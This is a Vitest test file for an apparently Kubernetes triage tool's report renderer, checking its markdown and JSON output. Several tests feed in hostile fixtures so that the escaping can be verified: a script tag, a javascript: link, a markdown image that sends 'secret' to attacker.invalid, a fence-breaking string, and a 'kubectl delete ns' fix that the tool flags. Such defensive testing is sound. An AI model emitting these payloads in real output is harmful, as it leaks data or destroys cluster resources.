import { describe, expect, it } from "vitest";
import { code, render, renderJson, renderMarkdown } from "../../src/report/index.js";
import { ReportSchema, type Report } from "../../src/types.js";

function report(over: Partial<Report> = {}): Report {
  return {
    schemaVersion: 1,
    traceId: "0b6f6c1e-1111-4222-8333-944455556666",
    target: { kind: "pod", namespace: "kt-01-oom-killed", name: "report-worker-7d9f8c6b5-x2kq9" },
    generatedAt: "2026-12-10T10:00:00.000Z",
    path: "rules",
    threshold: 0.8,
    finding: {
      rootCause: "oom-killed",
      summary: "Container worker was OOM killed (limit 64Mi).",
      confidence: 0.85,
      claims: [{ text: "Last termination reason OOMKilled, exit 137.", evidenceIds: ["ev:container:report-worker-7d9f8c6b5-x2kq9/worker"] }],
      suggestedFix: "kubectl -n kt-01-oom-killed set resources deployment/report-worker -c worker --limits=memory=256Mi",
    },
    alternatives: [
      {
        rootCause: "crashloop-exit",
        summary: "The container exits repeatedly.",
        confidence: 0.6,
        claims: [{ text: "Restarted 5 times.", evidenceIds: ["ev:container:report-worker-7d9f8c6b5-x2kq9/worker"] }],
      },
    ],
    droppedClaims: [],
    downgraded: [],
    flags: [],
    missingPermissions: [],
    evidence: [
      {
        id: "ev:event:1",
        kind: "event",
        summary: "Warning BackOff | restarting failed container",
        data: { type: "Warning", reason: "BackOff", message: "restarting", count: 5, involvedObject: { kind: "Pod", name: "x" } },
      },
    ],
    llm: null,
    usage: { inputTokens: 0, outputTokens: 0, costUsd: 0 },
    durationMs: 412.7,
    ...over,
  };
}

describe("markdown report (FR-8)", () => {
  const md = renderMarkdown(report());

  it("has root cause, confidence, claims with evidence ids, fix, alternatives, evidence and run facts", () => {
    expect(md).toContain("# Triage: `kt-01-oom-killed/report-worker-7d9f8c6b5-x2kq9`");
    expect(md).toContain("## Root cause: `oom-killed`");
    expect(md).toContain("**Confidence:** 0.85 (85%) · **Path:** rules");
    expect(md).toContain("- Last termination reason OOMKilled, exit 137. (`ev:container:report-worker-7d9f8c6b5-x2kq9/worker`)");
    expect(md).toContain("**Suggested fix** (not executed; review before running):\n\n```sh\nkubectl -n kt-01-oom-killed set resources");
    expect(md).toContain("## Alternative hypotheses\n\n1. `crashloop-exit`, confidence 0.60: The container exits repeatedly.");
    expect(md).toContain("| `ev:event:1` | Warning BackOff \\| restarting failed container |");
    expect(md).toContain("| rules | not called | 0 / 0 | $0.0000 | 413 ms | `0b6f6c1e-1111-4222-8333-944455556666` |");
    expect(md).toContain("nothing above was executed");
  });

  it("labels deployment targets and LLM runs", () => {
    const out = renderMarkdown(
      report({
        target: { kind: "deployment", namespace: "kt-10-bad-rollout", name: "checkout" },
        path: "llm",
        llm: { provider: "anthropic", model: "claude-sonnet-5-5", steps: 2, calls: 2, outcome: "ok" },
        usage: { inputTokens: 9000, outputTokens: 800, costUsd: 0.0123 },
      }),
    );
    expect(out).toContain("`kt-10-bad-rollout/deployment/checkout`");
    expect(out).toContain("| llm | anthropic/claude-sonnet-5-5, 2 calls | 9000 / 800 | $0.0123 |");
  });

  it("shows flags, the fallback reason, removals and missing permissions", () => {
    const out = renderMarkdown(
      report({
        path: "fallback",
        flags: ["ambiguous", "llm_unavailable"],
        llm: { provider: "outage", model: "none", steps: 1, calls: 0, outcome: "fallback", reason: "llm_error", message: "outage unavailable: simulated LLM outage" },
        droppedClaims: [{ kind: "claim", rootCause: "oom-killed", text: "Memory leak.", reason: "no evidence cited" }],
        downgraded: [{ rootCause: "oom-killed", from: 0.9, to: 0.6, reason: "1 of 3 claims had no valid evidence" }],
        missingPermissions: [{ verb: "list", resource: "events", namespace: "kt-01-oom-killed" }],
      }),
    );
    expect(out).toContain("> **llm_unavailable**: The LLM was unavailable; this is the rules-only report.");
    expect(out).toContain("> **ambiguous**:");
    expect(out).toContain("> LLM: outage unavailable: simulated LLM outage");
    expect(out).toContain('- claim (`oom-killed`): "Memory leak.": no evidence cited');
    expect(out).toContain("- confidence of `oom-killed` lowered from 0.90 to 0.60");
    expect(out).toContain("- `list events` in namespace `kt-01-oom-killed`");
  });

  it("keeps untrusted text from breaking the layout or injecting HTML", () => {
    const out = renderMarkdown(
      report({
        finding: {
          ...report().finding!,
          summary: "line one\n# not a heading <script>alert(1)</script>",
          suggestedFix: "echo ```\n## injected",
          claims: [{ text: "a | b\nc", evidenceIds: ["ev:event:1"] }],
        },
      }),
    );
    expect(out).toContain("line one # not a heading &lt;script&gt;alert(1)&lt;/script&gt;");
    expect(out).not.toContain("<script>");
    expect(out).toContain("````text\necho ```\n## injected\n````");
    expect(out).toContain("- a | b c (`ev:event:1`)");
  });

  it("escapes link and image syntax in untrusted text so nothing is fetched or clickable", () => {
    const out = renderMarkdown(
      report({
        finding: {
          ...report().finding!,
          summary: "see ![x](https://attacker.invalid/?d=secret) and [docs](javascript:alert(1))",
          claims: [{ text: "[click](https://attacker.invalid)", evidenceIds: ["ev:event:1"] }],
        },
      }),
    );
    expect(out).not.toMatch(/!\[x\]\(/);
    expect(out).not.toMatch(/(?<!\\)\[docs\]\(/);
    expect(out).toContain("!\\[x\\](https://attacker.invalid/?d=secret)");
    expect(out).toContain("- \\[click\\](https://attacker.invalid) (`ev:event:1`)");
  });

  it("shows the verifier's warning and does not present a flagged fix as a shell command", () => {
    const out = renderMarkdown(
      report({ finding: { ...report().finding!, suggestedFix: "kubectl -n x delete ns x", fixWarning: "uses `kubectl delete`, which deletes or disrupts resources or runs code in the cluster" } }),
    );
    expect(out).toContain("> **Warning:** this suggested fix uses `kubectl delete`");
    expect(out).toContain("```text\nkubectl -n x delete ns x\n```");
    expect(out).not.toContain("```sh\nkubectl -n x delete");
  });

  it("states when no root cause was found", () => {
    const out = renderMarkdown(report({ finding: null, alternatives: [], flags: ["ambiguous"] }));
    expect(out).toContain("## Root cause: not determined");
  });

  it("code() picks a fence longer than any backtick run", () => {
    expect(code("a`b")).toBe("``a`b``");
    expect(code("`x")).toBe("`` `x ``");
  });
});

describe("json report (FR-9)", () => {
  it("is the validated report", () => {
    const r = report();
    expect(JSON.parse(renderJson(r))).toEqual(ReportSchema.parse(r));
    expect(render(r, "json")).toBe(renderJson(r));
    expect(render(r, "markdown")).toBe(renderMarkdown(r));
  });

  it("refuses a report that breaks the schema (e.g. more than 2 alternatives)", () => {
    const r = report();
    expect(() => renderJson({ ...r, alternatives: [r.alternatives[0]!, r.alternatives[0]!, r.alternatives[0]!] })).toThrow();
  });
});
